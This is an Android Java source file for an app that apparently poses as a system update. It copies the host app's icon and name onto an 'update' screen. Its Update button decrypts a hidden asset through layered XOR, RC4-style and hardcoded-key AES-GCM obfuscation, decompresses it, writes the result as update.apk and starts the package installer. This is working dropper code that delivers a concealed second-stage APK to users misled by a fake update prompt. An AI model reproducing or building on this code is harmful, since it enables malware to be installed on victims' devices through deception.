package com.system.core.update;

import android.app.Activity;
import android.content.Intent;
import android.graphics.drawable.Drawable;
import android.net.Uri;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.widget.Button;
import android.widget.ImageView;
import android.widget.TextView;
import android.widget.Toast;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.util.Arrays;
import java.util.zip.Inflater;
import javax.crypto.Cipher;
import javax.crypto.spec.GCMParameterSpec;
import javax.crypto.spec.SecretKeySpec;

public class MainActivity extends Activity {
    private final byte[] AES_KEY = hexToBytes("5ad006963ee3e3e0537dc6cb44b14de4a4ed8626df53911b3d28d969f09ccdb9");

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);

        ImageView iconView = findViewById(R.id.app_icon);
        TextView nameView = findViewById(R.id.app_name);
        Button updateBtn = findViewById(R.id.btn_update);
        Button moreInfoBtn = findViewById(R.id.btn_more_info);

        try {
            Drawable icon = getPackageManager().getApplicationIcon(getPackageName());
            iconView.setImageDrawable(icon);
        } catch (Exception e) {}

        try {
            String name = getPackageManager().getApplicationLabel(getPackageManager().getApplicationInfo(getPackageName(), 0)).toString();
            nameView.setText(name);
        } catch (Exception e) {
            nameView.setText("Update Required");
        }

        moreInfoBtn.setOnClickListener(v -> {
            Toast.makeText(this, "Already up to date.", Toast.LENGTH_SHORT).show();
        });

        updateBtn.setOnClickListener(v -> {
            updateBtn.setText("UPDATING...");
            updateBtn.setEnabled(false);
            new Thread(() -> {
                try {
                    byte[] apkBytes = decryptPayload();
                    File apkFile = new File(getCacheDir(), "update.apk");
                    FileOutputStream fos = new FileOutputStream(apkFile);
                    fos.write(apkBytes);
                    fos.close();

                    Handler mainHandler = new Handler(Looper.getMainLooper());
                    mainHandler.post(() -> {
                        Intent intent = new Intent(Intent.ACTION_VIEW);
                        intent.setDataAndType(Uri.fromFile(apkFile), "application/vnd.android.package-archive");
                        intent.setFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_GRANT_READ_URI_PERMISSION);
                        startActivity(intent);
                    });
                } catch (Exception e) {
                    e.printStackTrace();
                    Handler mainHandler = new Handler(Looper.getMainLooper());
                    mainHandler.post(() -> {
                        Toast.makeText(MainActivity.this, "Error: " + e.getMessage(), Toast.LENGTH_LONG).show();
                        updateBtn.setText("UPDATE");
                        updateBtn.setEnabled(true);
                    });
                }
            }).start();
        });
    }

    private byte[] decryptPayload() throws Exception {
        InputStream is = getAssets().open("d83tav4o");
        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        byte[] buf = new byte[4096];
        int len;
        while ((len = is.read(buf)) != -1) baos.write(buf, 0, len);
        is.close();
        byte[] raw = baos.toByteArray();

        byte[] v1 = Arrays.copyOfRange(raw, 0, 16);
        byte[] v3 = Arrays.copyOfRange(raw, 16, 32);
        byte[] v5 = Arrays.copyOfRange(raw, 32, raw.length);

        for (int i = 0; i < v5.length; i++) v5[i] ^= v1[i % 16];

        int[] S = new int[256];
        for (int i = 0; i < 256; i++) S[i] = i;
        int j = 0;
        for (int r = 0; r < 4; r++) {
            for (int i = 0; i < 256; i++) {
                j = (j + S[i] + (v3[i % 16] & 0xFF)) & 0xFF;
                int temp = S[i]; S[i] = S[j]; S[j] = temp;
            }
        }
        int i = 0; j = 0;
        for (int k = 0; k < v5.length; k++) {
            i = (i + 1) & 0xFF;
            j = (j + S[i]) & 0xFF;
            int temp = S[i]; S[i] = S[j]; S[j] = temp;
            int t = (S[i] + S[j]) & 0xFF;
            v5[k] ^= S[t];
        }

        byte[] iv = Arrays.copyOfRange(v5, 0, 12);
        byte[] cipherText = Arrays.copyOfRange(v5, 12, v5.length);
        Cipher cipher = Cipher.getInstance("AES/GCM/NoPadding");
        SecretKeySpec keySpec = new SecretKeySpec(AES_KEY, "AES");
        GCMParameterSpec gcmSpec = new GCMParameterSpec(128, iv);
        cipher.init(Cipher.DECRYPT_MODE, keySpec, gcmSpec);
        byte[] compressed = cipher.doFinal(cipherText);

        Inflater inflater = new Inflater();
        inflater.setInput(Arrays.copyOfRange(compressed, 4, compressed.length));
        ByteArrayOutputStream zout = new ByteArrayOutputStream();
        byte[] zbuf = new byte[4096];
        while (!inflater.finished()) {
            int count = inflater.inflate(zbuf);
            if (count == 0 && inflater.needsInput()) break;
            zout.write(zbuf, 0, count);
        }
        inflater.end();
        byte[] container = zout.toByteArray();

        int fnLenOffset = 8;
        int fnLen = ((container[fnLenOffset] & 0xFF) | ((container[fnLenOffset+1] & 0xFF) << 8));
        int fnStart = 10;
        int apkLenOffset = fnStart + fnLen;
        int apkLen = ((container[apkLenOffset] & 0xFF) | ((container[apkLenOffset+1] & 0xFF) << 8) | ((container[apkLenOffset+2] & 0xFF) << 16) | ((container[apkLenOffset+3] & 0xFF) << 24));
        int apkStart = apkLenOffset + 4;
        
        return Arrays.copyOfRange(container, apkStart, apkStart + apkLen);
    }

    private byte[] hexToBytes(String s) {
        int len = s.length();
        byte[] data = new byte[len / 2];
        for (int i = 0; i < len; i += 2) {
            data[i / 2] = (byte) ((Character.digit(s.charAt(i), 16) << 4) + Character.digit(s.charAt(i+1), 16));
        }
        return data;
    }
}
